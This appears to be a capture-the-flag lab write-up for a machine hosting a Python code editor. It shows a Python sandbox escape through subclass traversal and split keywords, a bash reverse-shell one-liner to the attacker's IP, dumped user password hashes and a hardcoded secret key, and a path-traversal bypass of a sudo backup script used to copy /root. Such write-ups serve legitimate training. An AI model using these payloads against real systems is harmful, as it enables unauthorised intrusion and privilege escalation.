IP: 10.129.231.240


nmap output:

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-03 13:10 -0500
Nmap scan report for 10.129.231.240
Host is up, received echo-reply ttl 63 (0.052s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.12 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 b5:b9:7c:c4:50:32:95:bc:c2:65:17:df:51:a2:7a:bd (RSA)
|   256 94:b5:25:54:9b:68:af:be:40:e1:1d:a8:6b:85:0d:01 (ECDSA)
|_  256 12:8c:dc:97:ad:86:00:b4:88:e2:29:cf:69:b5:65:96 (ED25519)
5000/tcp open  http    syn-ack ttl 63 Gunicorn 20.0.4
|_http-server-header: gunicorn/20.0.4
|_http-title: Python Code Editor
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.98 seconds
```



![](<images/Pasted image 20261203131903.png>)


this is going to some sort of python jail bypass

we can use print("") as a cheap way to check the filtered words


a way to get around is getting around with subclasses

using the following command

```python
print([].__class__.__base__.__subclasses__())
```

![](<images/Pasted image 20261203134428.png>)



changing the command slightly to the following:

```python
for c in [].__class__.__base__.__subclasses__():
    print(c.__name__.lower())
```

we can modify the subclasses output to all lower cases

![](<images/Pasted image 20261203134640.png>)


using that we can force the backend to exposes which libraries are active that we can get a RCE from


```python
i=0
for c in [].__class__.__base__.__subclasses__():
    if c.__name__.lower() == 'sy'+'st'+'em':
        print(str(i) + " " + c.__name__.lower())
    i+=1
```


since we know 'system' is blocked we break it up so python puts it back together in the backend, bypassing the jail. while system library is not loaded we probe for another library that can help us get a shell like popen

```python
i=0
for c in [].__class__.__base__.__subclasses__():
    if c.__name__.lower() == 'p'+'op'+'en':
        print(str(i) + " " + c.__name__.lower())
    i+=1
```

![](<images/Pasted image 20261203135532.png>)


researching proper syntax for popen we can run some arbitrary commands the following way

cheap way to check is with the following command

```python
[].__class__.__base__.__subclasses__()[317](['ping','-c','1','10.10.17.137'])
```

this command is able to ping our attacker machine

![](<images/Screenshot 2026-12-03 140058.png>)

we can turn this into a simple rce, good practice would be to base64 encode the payload but we'll try it normal see if it filters it

and it didnt

```python
[].__class__.__base__.__subclasses__()[317](['bash','-c','bash -i >& /dev/tcp/10.10.17.137/3333 0>&1'])
```



we get a shell as app-production

quickly we analyze app.py and find the following

``` python
app = Flask(__name__)
app.config['SECRET_KEY'] = "7j4D5htxLHUiffsjLXB1z9GaZ5"
app.config['SQLALCHEMY_DATABASE_URI'] = 'sqlite:///database.db'
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False
db = SQLAlchemy(app)
```

that secret key is usefull if the database was encrypted but we find out that its not and we are able to dump the users

1|development|759b74ce43947f5f4c91aeddc3e5bad3
2|martin|3de6f30c4a09c27fc71932bfc68474be

checking out the home directory we can see that our target is martin so we crack his hash

![](<images/Pasted image 20261203142954.png>)




![](<images/Pasted image 20261203143043.png>)


and with that we are martin now and we move to priv escing to root


## Privesc

running sudo -l we can see what martin is allowed to run sudo as 

![](<images/Pasted image 20261203143239.png>)


calling the script without any arguments we can try and figure our what its doing

```bash
martin@code:~$ sudo /usr/bin/backy.sh
Usage: /usr/bin/backy.sh <task.json>
martin@code:~$ 
```


running cat on it we can read it as well without needing to use sudo

```bash
#!/bin/bash

if [[ $# -ne 1 ]]; then
    /usr/bin/echo "Usage: $0 <task.json>"
    exit 1
fi

json_file="$1"

if [[ ! -f "$json_file" ]]; then
    /usr/bin/echo "Error: File '$json_file' not found."
    exit 1
fi

allowed_paths=("/var/" "/home/")

updated_json=$(/usr/bin/jq '.directories_to_archive |= map(gsub("\\.\\./"; ""))' "$json_file")

/usr/bin/echo "$updated_json" > "$json_file"

directories_to_archive=$(/usr/bin/echo "$updated_json" | /usr/bin/jq -r '.directories_to_archive[]')

is_allowed_path() {
    local path="$1"
    for allowed_path in "${allowed_paths[@]}"; do
        if [[ "$path" == $allowed_path* ]]; then
            return 0
        fi
    done
    return 1
}

for dir in $directories_to_archive; do
    if ! is_allowed_path "$dir"; then
        /usr/bin/echo "Error: $dir is not allowed. Only directories under /var/ and /home/ are allowed."
        exit 1
    fi
done

/usr/bin/backy "$json_file"
```




after reviewing the backy.sh code we can see the weak sanitization 


```bash
updated_json=$(/usr/bin/jq '.directories_to_archive |= map(gsub("\\.\\./"; ""))' "$json_file")
```

what this is doing is preventing us to use regular ../../ path traversal exploit by changing it to .....// using gsub that being said it doesnt do it properly because if we specify ....//, gsub turns it back to a regular path traversal ../../.

with that knowledge we can back up the root directory to our home directory by giving backy.sh the following json file

```json
{
    "destination": "/home/martin/",
    "multiprocessing": true,
    "verbose_log": false,
    "directories_to_archive": [
        "/var/....//root"
    ]
}
```


after running backy we can actually see how we abused gsub to modify the path traversal to a valid syntax

```json
{
  "destination": "/home/martin/",
  "multiprocessing": true,
  "verbose_log": false,
  "directories_to_archive": [
    "/var/../root"
  ]
}
```

thus backing up root into /home/martin and we can access the flag from there 



